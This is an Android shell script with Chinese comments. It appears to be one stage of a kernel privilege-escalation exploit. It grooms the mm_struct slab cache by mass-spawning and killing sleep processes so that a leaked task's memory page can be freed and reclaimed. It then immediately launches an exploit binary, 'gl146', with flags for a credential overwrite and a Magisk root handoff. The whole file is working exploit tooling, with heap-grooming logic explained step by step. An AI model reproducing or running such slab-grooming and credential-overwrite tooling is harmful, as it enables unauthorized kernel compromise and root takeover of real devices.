#!/system/bin/sh
# surplus_then_fire.sh — 单次实验：造 mm_struct 盈余 → 集中释放 → 立刻点火
#
# 原理（2026-10-02 定位）：目标块 = mm_struct 的 slab（16×1KB=16KB=order-2）。
# 该页只有当 slab "整页 16 个对象全空" 才会还给伙伴系统。设备当前 mm_struct 缓存
# 恒为 100% 占用（256/256、16/16），所以我们的 leak child 的 mm 和别人的 mm 共享 slab
# ⇒ 永远不空 ⇒ 永远抢不到 ⇒ 100% miss。
#
# 思路：先给缓存制造大量**空 slab**（fork+exec 真分配 mm_struct，再集中 kill），
# 让内核把多余的空 slab 归还伙伴系统、缓存自身留下若干空 slab；随后立刻点火，
# 使 leak child 的 mm_struct **独占一个（原本空的）slab** —— 这样 kill 它时该页能整体变空
# 并被归还，我们的 frag 才有机会回收它。
#
# 注意：必须 fork+exec 真二进制（/system/bin/sleep）；shell 内建的 sleep 走 vfork，不分配 mm。

cd /data/local/tmp || exit 1
chmod 755 gl146 2>/dev/null
rm -f surplus.log fire.log

G="$(grep '^mm_struct' /proc/slabinfo)"
echo "gate-before : $G" > surplus.log

N="${1:-256}"
i=0
while [ $i -lt "$N" ]; do
  /system/bin/sleep 45 &
  i=$((i+1))
done
sleep 1
echo "gate-surplus: $(grep '^mm_struct' /proc/slabinfo)" >> surplus.log

# 集中释放：让空 slab 归还伙伴系统
for p in $(jobs -p); do kill -9 $p 2>/dev/null; done

# 立刻点火（同一条 shell，无 adb 往返间隙）
GHOSTLOCK_CE=locked GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 \
  GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 \
  GHOSTLOCK_CHILD_EXIT_SECS=60 GHOSTLOCK_HANDOFF=magisk \
  setsid nohup ./gl146 >> fire.log 2>&1 </dev/null &

sleep 1
echo "gate-at-fire: $(grep '^mm_struct' /proc/slabinfo)" >> surplus.log
echo "launched (surplus=$N)"
